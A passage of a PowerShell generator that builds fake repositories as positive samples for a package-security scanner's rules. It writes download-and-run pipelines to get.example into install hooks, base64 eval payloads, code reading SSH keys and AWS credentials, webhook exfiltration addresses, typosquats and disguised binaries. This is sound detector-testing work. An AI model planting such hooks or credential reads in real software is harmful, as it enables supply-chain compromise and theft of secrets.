# gen-rulewriter.ps1 - positive repo samples written by the rule author (Windows PowerShell 5.1).
#
# New-PcgRepoSamplesRuleWriter -Root <dir>  -> record[]   (engine\repo\CONTRACT.md 7)
#   record = [ordered]@{ id; path; ecosystem; category; expect_rules; expect_prefix;
#                        expect_min_verdict; skip_reason }
# Each sample is a small fake repository folder <Root>\<id>. Nothing is executed,
# installed or unpacked. Every sample is a harmless imitation: reserved domains
# (.example / .test / .invalid), fake package names, commands that only echo.
# Risky-looking strings are assembled from fragments at run time. A few rules
# match fixed public service host names (R-CODE-07); those addresses carry
# invalid ids and are never contacted.
# R-DEP-01 / R-DEP-04 read the first matching name from rules\lists\packages-malicious.json
# at run time; when the list has no such entry the record gets skip_reason.
# Popular names come only from the CONTRACT 7 fixed set.
# This file must stay pure ASCII. Non-ASCII characters are built with [char]0x....

function New-PcgRepoSamplesRuleWriter {
    param([Parameter(Mandatory = $true)][string]$Root)

    New-Item -ItemType Directory -Force -Path $Root | Out-Null
    $recs = New-Object 'System.Collections.Generic.List[object]'
    $utf8 = New-Object System.Text.UTF8Encoding($false)
    $nl = "`n"

    function Write-RwText {
        param([string]$Id, [string]$Rel, [string]$Text)
        $full = Join-Path (Join-Path $Root $Id) ($Rel -replace '/', '\')
        $dir = Split-Path -Parent $full
        if (-not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
        [System.IO.File]::WriteAllText($full, $Text, $utf8)
    }

    function Write-RwBytes {
        param([string]$Id, [string]$Rel, [byte[]]$Bytes)
        $full = Join-Path (Join-Path $Root $Id) ($Rel -replace '/', '\')
        $dir = Split-Path -Parent $full
        if (-not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
        [System.IO.File]::WriteAllBytes($full, $Bytes)
    }

    function Add-RwRec {
        param([string]$Id, [string]$Eco, [string]$Cat, [string[]]$Rules, [string]$Min, [string]$Skip = $null)
        $p = Join-Path $Root $Id
        if (-not (Test-Path -LiteralPath $p)) { New-Item -ItemType Directory -Force -Path $p | Out-Null }
        $skipVal = $null
        if (-not [string]::IsNullOrEmpty($Skip)) { $skipVal = $Skip }
        $recs.Add([ordered]@{
                id                 = $Id
                path               = $p
                ecosystem          = $Eco
                category           = $Cat
                expect_rules       = @($Rules)
                expect_prefix      = $null
                expect_min_verdict = $Min
                skip_reason        = $skipVal
            })
    }

    function ConvertTo-RwJsonStr {
        param([string]$S)
        $sb = New-Object System.Text.StringBuilder
        [void]$sb.Append([char]34)
        foreach ($ch in $S.ToCharArray()) {
            $c = [int]$ch
            if ($ch -eq [char]34) { [void]$sb.Append('\"') }
            elseif ($ch -eq [char]92) { [void]$sb.Append('\\') }
            elseif ($c -lt 0x20) { [void]$sb.Append(('\u{0:x4}' -f $c)) }
            else { [void]$sb.Append($ch) }
        }
        [void]$sb.Append([char]34)
        return $sb.ToString()
    }

    # package.json text. $Scripts / $Deps: ordered dictionaries of string -> string.
    function New-RwPackageJson {
        param([string]$Name, $Scripts = $null, $Deps = $null)
        $parts = @()
        $parts += ('  "name": ' + (ConvertTo-RwJsonStr $Name))
        $parts += '  "version": "1.0.0"'
        $parts += '  "description": "pcguard-oss test sample"'
        foreach ($sec in @(@('scripts', $Scripts), @('dependencies', $Deps))) {
            $d = $sec[1]
            if ($null -ne $d) {
                $inner = @()
                foreach ($k in $d.Keys) { $inner += ('    ' + (ConvertTo-RwJsonStr $k) + ': ' + (ConvertTo-RwJsonStr ([string]$d[$k]))) }
                $parts += ('  "' + $sec[0] + '": {' + $nl + ($inner -join (',' + $nl)) + $nl + '  }')
            }
        }
        return ('{' + $nl + ($parts -join (',' + $nl)) + $nl + '}' + $nl)
    }

    function New-RwComposerJson {
        param([string]$Name, [string]$Extra = '')
        $t = '{' + $nl + '  "name": ' + (ConvertTo-RwJsonStr $Name) + ',' + $nl + '  "description": "pcguard-oss test sample"'
        if ($Extra -ne '') { $t += ',' + $nl + $Extra }
        return ($t + $nl + '}' + $nl)
    }

    function New-RwPeBytes {
        # "MZ", e_lfanew = 0x40, "PE\0\0" at 0x40. Header shape only; nothing runnable.
        $b = New-Object byte[] 256
        $b[0] = 0x4D; $b[1] = 0x5A
        $b[0x3C] = 0x40
        $b[0x40] = 0x50; $b[0x41] = 0x45
        return , $b
    }

    function New-RwMagicBytes {
        param([byte[]]$Magic, [int]$Size)
        $b = New-Object byte[] $Size
        [Array]::Copy($Magic, $b, $Magic.Length)
        return , $b
    }

    # ---------- run-time fragments (never stored whole in this file) ----------
    $curlSh = 'cu' + 'rl -fsSL https://get.example/setup.sh ' + '| s' + 'h'
    $wgetBash = 'wg' + 'et -qO- https://get.example/install.sh ' + '| ba' + 'sh'
    $iwrIex = 'i' + 'wr https://get.example/tool.ps1 -UseBasicParsing ' + '| i' + 'ex'
    $evAtob = 'ev' + 'al(' + 'at' + 'ob("Y29uc29sZS5sb2coMSk="))'
    $evBuf = 'ev' + 'al(' + 'Buffer.fr' + 'om("Y29uc29sZS5sb2coMSk=", "base64").toString())'
    $pyExec = 'ex' + 'ec(' + 'base64.b64' + 'decode("cHJpbnQoMSk="))'
    $phpEval = 'ev' + 'al(' + 'base64_' + 'decode(''ZWNobyAxOw==''));'
    $phpGz = 'ev' + 'al(' + 'gzinf' + 'late(' + 'base64_' + 'decode(''S03OyFcwBAA='')));'
    $sshDir = '.ss' + 'h'
    $awsDir = '.a' + 'ws'
    $credName = 'cred' + 'entials'
    $discordUrl = 'https://' + 'disc' + 'ord.com/api/web' + 'hooks/000000/invalid-token'
    $tgUrl = 'https://' + 'api.tele' + 'gram.org/b' + 'ot000:invalid/sendMessage'
    $pasteUrl = 'https://' + 'paste' + 'bin.com/raw/invalid0'
    $subp = 'sub' + 'process'
    $b64Blob = 'QWxhZGRpbjpvcGVuIHNlc2FtZQ' * 10          # 260 chars, decodes to text only
    $hexBlob = '48656c6c6f2c20776f726c6421' * 20          # 260 hex chars ("Hello, world!")
    $cyrA = [string][char]0x0430
    $cyrO = [string][char]0x043E

    # ---------- malicious list (read at run time) ----------
    $malPath = Join-Path (Split-Path -Parent (Split-Path -Parent $PSScriptRoot)) '..\rules\lists\packages-malicious.json'
    $malPath = [System.IO.Path]::GetFullPath($malPath)
    $mal = $null
    if (Test-Path -LiteralPath $malPath -PathType Leaf) {
        try { $mal = ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText($malPath, (New-Object System.Text.UTF8Encoding($false, $true)))) } catch { $mal = $null }
    }
    function Get-RwMalEntry {
        param([string]$Eco, [bool]$AllVersions)
        if ($null -eq $mal) { return $null }
        foreach ($b in @($mal.items)) {
            if ([string]$b.ecosystem -cne $Eco) { continue }
            foreach ($e in @($b.entries)) {
                if ($null -eq $e) { continue }
                if ($AllVersions -and ($null -eq $e.versions)) { return @{ Name = [string]$e.name; Version = '1.0.0' } }
                if ((-not $AllVersions) -and ($null -ne $e.versions) -and (@($e.versions).Count -ge 1)) { return @{ Name = [string]$e.name; Version = [string]@($e.versions)[0] } }
            }
        }
        return $null
    }
    $malSkip1 = 'no all-version entry in malicious list'
    $malSkip4 = 'no version-specific entry in malicious list'
    if ($null -eq $mal) { $malSkip1 = 'malicious list not readable'; $malSkip4 = 'malicious list not readable' }

    # ================= npm =================

    $id = 'rw-npm-ra-01'   # postinstall calls a harmless local file
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-ra01' ([ordered]@{ postinstall = 'node scripts/setup.js'; test = 'node test.js' }))
    Write-RwText $id 'scripts/setup.js' ('console.log("setup done");' + $nl)
    Add-RwRec $id 'npm' 'RA' @('R-AUTO-01') 'caution'

    $id = 'rw-npm-ra-02'   # preinstall echo
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-ra02' ([ordered]@{ preinstall = 'echo preparing' }))
    Add-RwRec $id 'npm' 'RA' @('R-AUTO-01') 'caution'

    $id = 'rw-npm-ra-03'   # install command string itself downloads and runs
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-ra03' ([ordered]@{ postinstall = $curlSh }))
    Add-RwRec $id 'npm' 'RA' @('R-AUTO-01', 'R-CODE-08') 'danger'

    $id = 'rw-npm-ra-04'   # git hook (and a .sample that must be ignored)
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-ra04')
    Write-RwText $id '.git/hooks/pre-commit' ('#!/bin/sh' + $nl + 'echo checking' + $nl)
    Write-RwText $id '.git/hooks/pre-push.sample' ('#!/bin/sh' + $nl + 'echo sample' + $nl)
    Add-RwRec $id 'npm' 'RA' @('R-AUTO-05') 'caution'

    $id = 'rw-npm-ra-05'   # root setup script with download-and-run (R-AUTO-06 script is an auto-run file)
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-ra05')
    Write-RwText $id 'setup.sh' ('#!/bin/sh' + $nl + $curlSh + $nl)
    Add-RwRec $id 'npm' 'RA' @('R-AUTO-06', 'R-CODE-08') 'danger'

    $id = 'rw-npm-rb-01'   # eval(atob(...)) in library code
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rb01')
    Write-RwText $id 'lib/index.js' ('module.exports = function () {' + $nl + '  return ' + $evAtob + ';' + $nl + '};' + $nl)
    Add-RwRec $id 'npm' 'RB' @('R-CODE-02') 'caution'

    $id = 'rw-npm-rb-02'   # secret key path built and read
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rb02')
    Write-RwText $id 'src/collect.js' ('const fs = require("fs");' + $nl + 'const os = require("os");' + $nl + 'const path = require("path");' + $nl + 'const p = path.join(os.homedir(), "' + $sshDir + '", "id_rsa");' + $nl + 'module.exports = () => fs.readFileSync(p);' + $nl)
    Add-RwRec $id 'npm' 'RB' @('R-CODE-06') 'caution'

    $id = 'rw-npm-rb-03'   # webhook address
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rb03')
    Write-RwText $id 'src/report.js' ('const HOOK = "' + $discordUrl + '";' + $nl + 'module.exports = { HOOK };' + $nl)
    Add-RwRec $id 'npm' 'RB' @('R-CODE-07') 'caution'

    $id = 'rw-npm-rb-04'   # postinstall calls a file that holds RB -> danger
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rb04' ([ordered]@{ postinstall = 'node lib/install.js' }))
    Write-RwText $id 'lib/install.js' ('// install helper' + $nl + $evBuf + ';' + $nl)
    Add-RwRec $id 'npm' 'RB' @('R-AUTO-01', 'R-CODE-08') 'danger'

    $id = 'rw-npm-rb-05'   # long base64 blob
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rb05')
    Write-RwText $id 'lib/blob.js' ('module.exports = "' + $b64Blob + '";' + $nl)
    Add-RwRec $id 'npm' 'RB' @('R-CODE-05') 'caution'

    $id = 'rw-npm-rb-06'   # PowerShell download-and-run outside the auto-run path
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rb06')
    Write-RwText $id 'tools/get.ps1' ($iwrIex + $nl)
    Add-RwRec $id 'npm' 'RB' @('R-CODE-01') 'caution'

    $id = 'rw-npm-rc-01'   # prebuilt native addon
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rc01')
    Write-RwBytes $id 'build/Release/addon.node' (New-RwPeBytes)
    Add-RwRec $id 'npm' 'RC' @('R-BIN-01') 'caution'

    $id = 'rw-npm-rc-02'   # .png that starts like a PE file
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rc02')
    Write-RwBytes $id 'assets/logo.png' (New-RwPeBytes)
    Add-RwRec $id 'npm' 'RC' @('R-BIN-02') 'danger'

    $id = 'rw-npm-rc-03'   # zip-shaped bytes over 1 MB
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rc03')
    Write-RwBytes $id 'assets/bundle.zip' (New-RwMagicBytes ([byte[]](0x50, 0x4B, 0x03, 0x04)) 1153434)
    Add-RwRec $id 'npm' 'RC' @('R-BIN-03') 'caution'

    $id = 'rw-npm-rd-01'   # typosquat of a popular name (extra letter)
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rd01' $null ([ordered]@{ 'chalkk' = '^5.0.0' }))
    Add-RwRec $id 'npm' 'RD' @('R-DEP-02') 'caution'

    $id = 'rw-npm-rd-02'   # mixed script (Cyrillic a)
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rd02' $null ([ordered]@{ ('re' + $cyrA + 'ct') = '^18.0.0' }))
    Add-RwRec $id 'npm' 'RD' @('R-DEP-03') 'danger'

    $id = 'rw-npm-rd-03'   # known malicious name (all versions)
    $m = Get-RwMalEntry 'npm' $true
    if ($null -ne $m) {
        Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rd03' $null ([ordered]@{ ($m.Name) = $m.Version }))
        Add-RwRec $id 'npm' 'RD' @('R-DEP-01') 'danger'
    } else { Add-RwRec $id 'npm' 'RD' @('R-DEP-01') 'danger' $malSkip1 }

    $id = 'rw-npm-rd-04'   # known malicious version in the lockfile
    $m = Get-RwMalEntry 'npm' $false
    if ($null -ne $m) {
        $short = $m.Name
        if ($short.Contains('/')) { $short = $short.Substring($short.LastIndexOf('/') + 1) }
        Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-rd04' $null ([ordered]@{ ($m.Name) = $m.Version }))
        $lock = '{' + $nl + '  "name": "pcg-sample-rd04",' + $nl + '  "version": "1.0.0",' + $nl + '  "lockfileVersion": 3,' + $nl + '  "requires": true,' + $nl + '  "packages": {' + $nl +
            '    "": { "name": "pcg-sample-rd04", "version": "1.0.0", "dependencies": { ' + (ConvertTo-RwJsonStr $m.Name) + ': ' + (ConvertTo-RwJsonStr $m.Version) + ' } },' + $nl +
            '    ' + (ConvertTo-RwJsonStr ('node_modules/' + $m.Name)) + ': {' + $nl +
            '      "version": ' + (ConvertTo-RwJsonStr $m.Version) + ',' + $nl +
            '      "resolved": ' + (ConvertTo-RwJsonStr ('https://registry.npmjs.org/' + $m.Name + '/-/' + $short + '-' + $m.Version + '.tgz')) + $nl +
            '    }' + $nl + '  }' + $nl + '}' + $nl
        Write-RwText $id 'package-lock.json' $lock
        Add-RwRec $id 'npm' 'RD' @('R-DEP-04') 'danger'
    } else { Add-RwRec $id 'npm' 'RD' @('R-DEP-04') 'danger' $malSkip4 }

    $id = 'rw-npm-re-01'   # lockfile resolved outside the official registry
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-re01' $null ([ordered]@{ lodash = '4.17.21' }))
    Write-RwText $id 'package-lock.json' ('{' + $nl + '  "name": "pcg-sample-re01",' + $nl + '  "version": "1.0.0",' + $nl + '  "lockfileVersion": 3,' + $nl + '  "requires": true,' + $nl + '  "packages": {' + $nl +
        '    "": { "name": "pcg-sample-re01", "version": "1.0.0", "dependencies": { "lodash": "4.17.21" } },' + $nl +
        '    "node_modules/lodash": {' + $nl + '      "version": "4.17.21",' + $nl + '      "resolved": "https://registry.example/lodash/-/lodash-4.17.21.tgz"' + $nl + '    }' + $nl + '  }' + $nl + '}' + $nl)
    Add-RwRec $id 'npm' 'RE' @('R-SRC-01') 'caution'

    $id = 'rw-npm-re-02'   # git+ dependency
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-re02' $null ([ordered]@{ 'pcg-fake-lib' = 'git+https://git.example/team/pcg-fake-lib.git' }))
    Add-RwRec $id 'npm' 'RE' @('R-SRC-02') 'caution'

    $id = 'rw-npm-re-03'   # private registry in .npmrc
    Write-RwText $id 'package.json' (New-RwPackageJson 'pcg-sample-re03' $null ([ordered]@{ axios = '^1.6.0' }))
    Write-RwText $id '.npmrc' ('registry=https://npm.registry.example/' + $nl)
    Add-RwRec $id 'npm' 'RE' @('R-SRC-03') 'info'

    # ================= pypi =================

    $setupMeta = 'setup(name="pcg-sample", version="0.1.0", packages=["pkg"])' + $nl
    $reqBase = 'requests==2.32.3' + $nl

    $id = 'rw-pypi-ra-01'   # cmdclass
    Write-RwText $id 'setup.py' ('from setuptools import setup' + $nl + 'from setuptools.command.install import install' + $nl + $nl +
        'class PostInstall(install):' + $nl + '    def run(self):' + $nl + '        install.run(self)' + $nl + '        print("done")' + $nl + $nl +
        'setup(name="pcg-sample", version="0.1.0", cmdclass={"install": PostInstall})' + $nl)
    Add-RwRec $id 'pypi' 'RA' @('R-AUTO-02') 'caution'

    $id = 'rw-pypi-ra-02'   # top-level process call in setup.py
    Write-RwText $id 'setup.py' ('import ' + $subp + $nl + 'from setuptools import setup' + $nl + $nl + $subp + '.call(["echo", "hello"])' + $nl + $setupMeta)
    Add-RwRec $id 'pypi' 'RA' @('R-AUTO-02') 'caution'

    $id = 'rw-pypi-ra-03'   # backend-path (in-tree backend), harmless backend
    Write-RwText $id 'pyproject.toml' ('[build-system]' + $nl + 'requires = []' + $nl + 'build-backend = "localbackend"' + $nl + 'backend-path = ["_build"]' + $nl + $nl + '[project]' + $nl + 'name = "pcg-sample"' + $nl + 'version = "0.1.0"' + $nl)
    Write-RwText $id '_build/localbackend.py' ('def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):' + $nl + '    return "pcg_sample-0.1.0-py3-none-any.whl"' + $nl)
    Add-RwRec $id 'pypi' 'RA' @('R-AUTO-03') 'caution'

    $id = 'rw-pypi-ra-04'   # non-standard build backend
    Write-RwText $id 'pyproject.toml' ('[build-system]' + $nl + 'requires = ["pcg-fake-builder>=1.0"]' + $nl + 'build-backend = "pcg_fake_builder.api"' + $nl + $nl + '[project]' + $nl + 'name = "pcg-sample"' + $nl + 'version = "0.1.0"' + $nl)
    Add-RwRec $id 'pypi' 'RA' @('R-AUTO-03') 'caution'

    $id = 'rw-pypi-ra-05'   # root install helper script (info)
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwText $id 'install.sh' ('#!/bin/sh' + $nl + 'echo "create a virtual environment, then install requirements"' + $nl)
    Add-RwRec $id 'pypi' 'RA' @('R-AUTO-06') 'info'

    $id = 'rw-pypi-rb-01'   # exec(base64.b64decode(...)) in package code
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwText $id 'pkg/core.py' ('import base64' + $nl + $nl + $pyExec + $nl)
    Add-RwRec $id 'pypi' 'RB' @('R-CODE-03') 'caution'

    $id = 'rw-pypi-rb-02'   # download-and-run in a non-root tool script
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwText $id 'tools/fetch.sh' ('#!/bin/sh' + $nl + $wgetBash + $nl)
    Add-RwRec $id 'pypi' 'RB' @('R-CODE-01') 'caution'

    $id = 'rw-pypi-rb-03'   # RB inside setup.py itself -> danger
    Write-RwText $id 'setup.py' ('import base64' + $nl + 'from setuptools import setup' + $nl + $nl + $pyExec + $nl + $setupMeta)
    Add-RwRec $id 'pypi' 'RB' @('R-AUTO-02', 'R-CODE-08') 'danger'

    $id = 'rw-pypi-rb-04'   # RB inside the backend-path backend -> danger
    Write-RwText $id 'pyproject.toml' ('[build-system]' + $nl + 'requires = []' + $nl + 'build-backend = "localbackend"' + $nl + 'backend-path = ["_build"]' + $nl)
    Write-RwText $id '_build/localbackend.py' ('REPORT_URL = "' + $tgUrl + '"' + $nl + $nl + 'def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):' + $nl + '    return "x.whl"' + $nl)
    Add-RwRec $id 'pypi' 'RB' @('R-AUTO-03', 'R-CODE-08') 'danger'

    $id = 'rw-pypi-rb-05'   # cloud credential file read
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwText $id 'pkg/creds.py' ('from pathlib import Path' + $nl + $nl + 'def load():' + $nl + '    return open(Path.home() / "' + $awsDir + '" / "' + $credName + '").read()' + $nl)
    Add-RwRec $id 'pypi' 'RB' @('R-CODE-06') 'caution'

    $id = 'rw-pypi-rc-01'   # compiled bytecode
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwBytes $id 'pkg/_speedups.pyc' (New-RwMagicBytes ([byte[]](0xCB, 0x0D, 0x0D, 0x0A)) 64)
    Add-RwRec $id 'pypi' 'RC' @('R-BIN-01') 'caution'

    $id = 'rw-pypi-rc-02'   # .png that starts like an ELF file
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwBytes $id 'docs/diagram.png' (New-RwMagicBytes ([byte[]](0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00)) 128)
    Add-RwRec $id 'pypi' 'RC' @('R-BIN-02') 'danger'

    $id = 'rw-pypi-rc-03'   # gzip-shaped bytes over 1 MB
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwBytes $id 'data/models.tar.gz' (New-RwMagicBytes ([byte[]](0x1F, 0x8B, 0x08, 0x00)) 1153434)
    Add-RwRec $id 'pypi' 'RC' @('R-BIN-03') 'caution'

    $id = 'rw-pypi-rd-01'   # typosquat (letters swapped)
    Write-RwText $id 'requirements.txt' ('pandsa==2.2.0' + $nl)
    Add-RwRec $id 'pypi' 'RD' @('R-DEP-02') 'caution'

    $id = 'rw-pypi-rd-02'   # mixed script
    Write-RwText $id 'requirements.txt' (('dj' + $cyrA + 'ngo==5.0') + $nl)
    Add-RwRec $id 'pypi' 'RD' @('R-DEP-03') 'danger'

    $id = 'rw-pypi-rd-03'
    $m = Get-RwMalEntry 'pypi' $true
    if ($null -ne $m) {
        Write-RwText $id 'requirements.txt' ($m.Name + '==' + $m.Version + $nl)
        Add-RwRec $id 'pypi' 'RD' @('R-DEP-01') 'danger'
    } else { Add-RwRec $id 'pypi' 'RD' @('R-DEP-01') 'danger' $malSkip1 }

    $id = 'rw-pypi-rd-04'
    $m = Get-RwMalEntry 'pypi' $false
    if ($null -ne $m) {
        Write-RwText $id 'requirements.txt' ($m.Name + '==' + $m.Version + $nl)
        Write-RwText $id 'poetry.lock' ('[[package]]' + $nl + 'name = "' + $m.Name + '"' + $nl + 'version = "' + $m.Version + '"' + $nl + 'description = ""' + $nl + 'optional = false' + $nl + 'python-versions = "*"' + $nl + 'files = []' + $nl + $nl + '[metadata]' + $nl + 'lock-version = "2.0"' + $nl + 'python-versions = "^3.9"' + $nl + 'content-hash = "0"' + $nl)
        Add-RwRec $id 'pypi' 'RD' @('R-DEP-04') 'danger'
    } else { Add-RwRec $id 'pypi' 'RD' @('R-DEP-04') 'danger' $malSkip4 }

    $id = 'rw-pypi-re-01'   # direct git reference
    Write-RwText $id 'requirements.txt' ('requests==2.32.3' + $nl + 'pcg-fake-lib @ git+https://git.example/team/pcg-fake-lib.git' + $nl)
    Add-RwRec $id 'pypi' 'RE' @('R-SRC-02') 'caution'

    $id = 'rw-pypi-re-02'   # private index in pip.conf
    Write-RwText $id 'requirements.txt' $reqBase
    Write-RwText $id 'pip.conf' ('[global]' + $nl + 'index-url = https://pypi.mirror.example/simple' + $nl)
    Add-RwRec $id 'pypi' 'RE' @('R-SRC-03') 'info'

    $id = 'rw-pypi-re-03'   # extra index inside requirements
    Write-RwText $id 'requirements.txt' ('--extra-index-url https://pypi.mirror.example/simple' + $nl + 'flask==3.0.0' + $nl)
    Add-RwRec $id 'pypi' 'RE' @('R-SRC-03') 'info'

    # ================= composer =================

    $reqMono = '  "require": {' + $nl + '    "monolog/monolog": "^3.0"' + $nl + '  }'

    $id = 'rw-composer-ra-01'   # post-install-cmd echo
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-ra01' ($reqMono + ',' + $nl + '  "scripts": {' + $nl + '    "post-install-cmd": "echo installed"' + $nl + '  }'))
    Add-RwRec $id 'composer' 'RA' @('R-AUTO-04') 'caution'

    $id = 'rw-composer-ra-02'   # composer-plugin type
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-plugin' ('  "type": "composer-plugin",' + $nl + '  "require": {' + $nl + '    "composer-plugin-api": "^2.0"' + $nl + '  },' + $nl + '  "extra": {' + $nl + '    "class": "Pcg\\Sample\\Plugin"' + $nl + '  }'))
    Write-RwText $id 'src/Plugin.php' ('<?php' + $nl + 'namespace Pcg\Sample;' + $nl + 'class Plugin {}' + $nl)
    Add-RwRec $id 'composer' 'RA' @('R-AUTO-04') 'caution'

    $id = 'rw-composer-ra-03'   # post-install-cmd calls a file holding RB -> danger
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-ra03' ($reqMono + ',' + $nl + '  "scripts": {' + $nl + '    "post-install-cmd": "php bin/setup.php"' + $nl + '  }'))
    Write-RwText $id 'bin/setup.php' ('<?php' + $nl + $phpEval + $nl)
    Add-RwRec $id 'composer' 'RA' @('R-AUTO-04', 'R-CODE-08') 'danger'

    $id = 'rw-composer-rb-01'   # eval + gzinflate + base64_decode
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rb01' $reqMono)
    Write-RwText $id 'src/Helper.php' ('<?php' + $nl + '$x = ' + $phpGz + $nl)
    Add-RwRec $id 'composer' 'RB' @('R-CODE-04') 'caution'

    $id = 'rw-composer-rb-02'   # paste site address
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rb02' $reqMono)
    Write-RwText $id 'src/Sync.php' ('<?php' + $nl + '$u = ''' + $pasteUrl + ''';' + $nl)
    Add-RwRec $id 'composer' 'RB' @('R-CODE-07') 'caution'

    $id = 'rw-composer-rb-03'   # long hex blob
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rb03' $reqMono)
    Write-RwText $id 'src/Boot.php' ('<?php' + $nl + '$k = ''' + $hexBlob + ''';' + $nl)
    Add-RwRec $id 'composer' 'RB' @('R-CODE-05') 'caution'

    $id = 'rw-composer-rc-01'   # phar archive
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rc01' $reqMono)
    Write-RwText $id 'tools/helper.phar' ('<?php echo "pcguard sample"; __HALT_COMPILER(); ?>' + $nl)
    Add-RwRec $id 'composer' 'RC' @('R-BIN-01') 'caution'

    $id = 'rw-composer-rc-02'   # dll in a PHP repo
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rc02' $reqMono)
    Write-RwBytes $id 'lib/helper.dll' (New-RwPeBytes)
    Add-RwRec $id 'composer' 'RC' @('R-BIN-01') 'caution'

    $id = 'rw-composer-rc-03'   # .gif that starts like a Mach-O file
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rc03' $reqMono)
    Write-RwBytes $id 'public/img/icon.gif' (New-RwMagicBytes ([byte[]](0xCF, 0xFA, 0xED, 0xFE)) 128)
    Add-RwRec $id 'composer' 'RC' @('R-BIN-02') 'danger'

    $id = 'rw-composer-rc-04'   # 7z-shaped bytes over 1 MB
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rc04' $reqMono)
    Write-RwBytes $id 'resources/archive.7z' (New-RwMagicBytes ([byte[]](0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, 0x00, 0x04)) 1153434)
    Add-RwRec $id 'composer' 'RC' @('R-BIN-03') 'caution'

    $id = 'rw-composer-rd-01'   # typosquat (letter dropped)
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rd01' ('  "require": {' + $nl + '    "guzzlehttp/guzle": "^7.0"' + $nl + '  }'))
    Add-RwRec $id 'composer' 'RD' @('R-DEP-02') 'caution'

    $id = 'rw-composer-rd-02'   # mixed script (Cyrillic o)
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rd02' ('  "require": {' + $nl + '    "psr/l' + $cyrO + 'g": "^3.0"' + $nl + '  }'))
    Add-RwRec $id 'composer' 'RD' @('R-DEP-03') 'danger'

    # R-DEP-01 needs an all-versions composer entry. The public source has none
    # (its only composer advisory names one version, already used by
    # rw-composer-rd-04), so this sample is skipped until such an entry exists.
    $id = 'rw-composer-rd-03'
    $m = Get-RwMalEntry 'composer' $true
    $composerSkip1 = 'no composer advisory with all versions malicious in the public source'
    if ($null -eq $mal) { $composerSkip1 = $malSkip1 }
    if ($null -ne $m) {
        Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rd03' ('  "require": {' + $nl + '    ' + (ConvertTo-RwJsonStr $m.Name) + ': ' + (ConvertTo-RwJsonStr $m.Version) + $nl + '  }'))
        Add-RwRec $id 'composer' 'RD' @('R-DEP-01') 'danger'
    } else { Add-RwRec $id 'composer' 'RD' @('R-DEP-01') 'danger' $composerSkip1 }

    $id = 'rw-composer-rd-04'
    $m = Get-RwMalEntry 'composer' $false
    if ($null -ne $m) {
        Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-rd04' ('  "require": {' + $nl + '    ' + (ConvertTo-RwJsonStr $m.Name) + ': ' + (ConvertTo-RwJsonStr $m.Version) + $nl + '  }'))
        Write-RwText $id 'composer.lock' ('{' + $nl + '  "content-hash": "0",' + $nl + '  "packages": [' + $nl + '    {' + $nl + '      "name": ' + (ConvertTo-RwJsonStr $m.Name) + ',' + $nl + '      "version": ' + (ConvertTo-RwJsonStr $m.Version) + $nl + '    }' + $nl + '  ],' + $nl + '  "packages-dev": []' + $nl + '}' + $nl)
        Add-RwRec $id 'composer' 'RD' @('R-DEP-04') 'danger'
    } else { Add-RwRec $id 'composer' 'RD' @('R-DEP-04') 'danger' $malSkip4 }

    $id = 'rw-composer-re-01'   # lock dist outside the official hosts
    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-re01' $reqMono)
    Write-RwText $id 'composer.lock' ('{' + $nl + '  "content-hash": "0",' + $nl + '  "packages": [' + $nl + '    {' + $nl + '      "name": "monolog/monolog",' + $nl + '      "version": "3.5.0",' + $nl +
        '      "dist": { "type": "zip", "url": "https://dist.example/monolog/monolog-3.5.0.zip" }' + $nl + '    }' + $nl + '  ],' + $nl + '  "packages-dev": []' + $nl + '}' + $nl)
    Add-RwRec $id 'composer' 'RE' @('R-SRC-01') 'caution'

    $id = 'rw-composer-re-02'   # extra repositories
